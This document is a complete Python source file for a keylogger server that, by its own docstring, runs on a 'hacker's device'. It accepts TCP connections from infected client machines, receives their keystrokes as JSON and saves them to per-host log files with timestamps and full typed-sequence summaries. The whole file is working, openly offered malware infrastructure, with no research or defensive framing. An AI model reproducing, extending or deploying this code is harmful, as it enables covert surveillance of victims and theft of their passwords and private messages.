#!/usr/bin/env python3
"""
Keylogger Server - Runs on hacker's device
Receives and logs keystrokes from client devices
"""

import socket
import json
import threading
from datetime import datetime
from collections import defaultdict
import os

class KeyloggerServer:
    def __init__(self, host='0.0.0.0', port=9999, log_dir='logs'):
        self.host = host
        self.port = port
        self.log_dir = log_dir
        self.socket = None
        self.clients = {}
        self.client_sessions = defaultdict(list)  # hostname -> list of keystrokes
        self.lock = threading.Lock()
        
        # Create log directory if it doesn't exist
        os.makedirs(self.log_dir, exist_ok=True)
    
    def format_key(self, key_str):
        """Format key string for better readability"""
        # Remove quotes and 'Key.' prefix
        key_str = key_str.replace("'", "")
        if key_str.startswith('Key.'):
            return f"[{key_str[4:]}]"
        return key_str
    
    def log_keystroke(self, hostname, keystroke_data):
        """Log keystroke to file and memory"""
        timestamp = datetime.fromisoformat(keystroke_data['timestamp'])
        key = self.format_key(keystroke_data['key'])
        
        with self.lock:
            self.client_sessions[hostname].append({
                'key': key,
                'timestamp': timestamp
            })
        
        # Write to log file
        log_file = os.path.join(self.log_dir, f"{hostname}_{timestamp.strftime('%Y%m%d')}.log")
        with open(log_file, 'a', encoding='utf-8') as f:
            f.write(f"[{timestamp.strftime('%Y-%m-%d %H:%M:%S')}] {key}\n")
        
        print(f"[{hostname}] {timestamp.strftime('%H:%M:%S')}: {key}")
    
    def generate_session_report(self, hostname, start_time, end_time):
        """Generate a session report for a time range"""
        with self.lock:
            keystrokes = [ks for ks in self.client_sessions[hostname] 
                         if start_time <= ks['timestamp'] <= end_time]
        
        if not keystrokes:
            return None
        
        report = {
            'hostname': hostname,
            'start_time': start_time,
            'end_time': end_time,
            'keystroke_count': len(keystrokes),
            'keystrokes': [ks['key'] for ks in keystrokes],
            'full_sequence': ''.join([ks['key'] for ks in keystrokes])
        }
        
        return report
    
    def print_session_summary(self, hostname):
        """Print a summary of all sessions for a hostname"""
        with self.lock:
            if hostname not in self.client_sessions or not self.client_sessions[hostname]:
                print(f"[!] No keystrokes recorded for {hostname}")
                return
            
            keystrokes = self.client_sessions[hostname]
            start_time = keystrokes[0]['timestamp']
            end_time = keystrokes[-1]['timestamp']
            
            print(f"\n{'='*60}")
            print(f"Session Summary for {hostname}")
            print(f"{'='*60}")
            print(f"Date: {start_time.strftime('%Y-%m-%d')}")
            print(f"Time Range: {start_time.strftime('%H:%M:%S')} to {end_time.strftime('%H:%M:%S')}")
            print(f"Total Keystrokes: {len(keystrokes)}")
            print(f"\nKeystroke Sequence:")
            print(''.join([ks['key'] for ks in keystrokes[:100]]))  # First 100 chars
            if len(keystrokes) > 100:
                print(f"... ({len(keystrokes) - 100} more keystrokes)")
            print(f"{'='*60}\n")
    
    def handle_client(self, client_socket, address):
        """Handle individual client connection"""
        hostname = None
        session_start = None
        
        print(f"[*] New connection from {address[0]}:{address[1]}")
        
        try:
            while True:
                # Receive message length
                length_bytes = client_socket.recv(4)
                if not length_bytes:
                    break
                
                length = int.from_bytes(length_bytes, byteorder='big')
                
                # Receive message
                data = b''
                while len(data) < length:
                    chunk = client_socket.recv(length - len(data))
                    if not chunk:
                        break
                    data += chunk
                
                if len(data) < length:
                    break
                
                # Parse JSON
                try:
                    message = json.loads(data.decode('utf-8'))
                except json.JSONDecodeError:
                    continue
                
                # Handle different message types
                if message['type'] == 'client_info':
                    hostname = message['hostname']
                    session_start = datetime.fromisoformat(message['session_start'])
                    self.clients[hostname] = {
                        'address': address,
                        'session_start': session_start,
                        'socket': client_socket
                    }
                    print(f"[*] Client registered: {hostname} (Session started: {session_start})")
                
                elif message['type'] == 'keystroke':
                    if not hostname:
                        hostname = message.get('hostname', address[0])
                    self.log_keystroke(hostname, message)
        
        except Exception as e:
            print(f"[!] Error handling client {address}: {e}")
        finally:
            if hostname:
                print(f"[*] Client {hostname} disconnected")
                if hostname in self.clients:
                    del self.clients[hostname]
                # Print session summary
                self.print_session_summary(hostname)
            client_socket.close()
    
    def start_server(self):
        """Start the keylogger server"""
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        try:
            self.socket.bind((self.host, self.port))
            self.socket.listen(5)
            print(f"[*] Keylogger server listening on {self.host}:{self.port}")
            print(f"[*] Logs will be saved to: {os.path.abspath(self.log_dir)}")
            print(f"[*] Waiting for client connections...\n")
            
            while True:
                client_socket, address = self.socket.accept()
                # Handle each client in a separate thread
                client_thread = threading.Thread(
                    target=self.handle_client,
                    args=(client_socket, address)
                )
                client_thread.daemon = True
                client_thread.start()
        
        except KeyboardInterrupt:
            print("\n[*] Shutting down server...")
        except Exception as e:
            print(f"[!] Server error: {e}")
        finally:
            if self.socket:
                self.socket.close()

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description='Keylogger Server')
    parser.add_argument('--host', default='0.0.0.0', help='Server hostname (default: 0.0.0.0)')
    parser.add_argument('--port', type=int, default=9999, help='Server port (default: 9999)')
    parser.add_argument('--log-dir', default='logs', help='Directory for log files (default: logs)')
    
    args = parser.parse_args()
    
    server = KeyloggerServer(host=args.host, port=args.port, log_dir=args.log_dir)
    server.start_server()

if __name__ == '__main__':
    main()

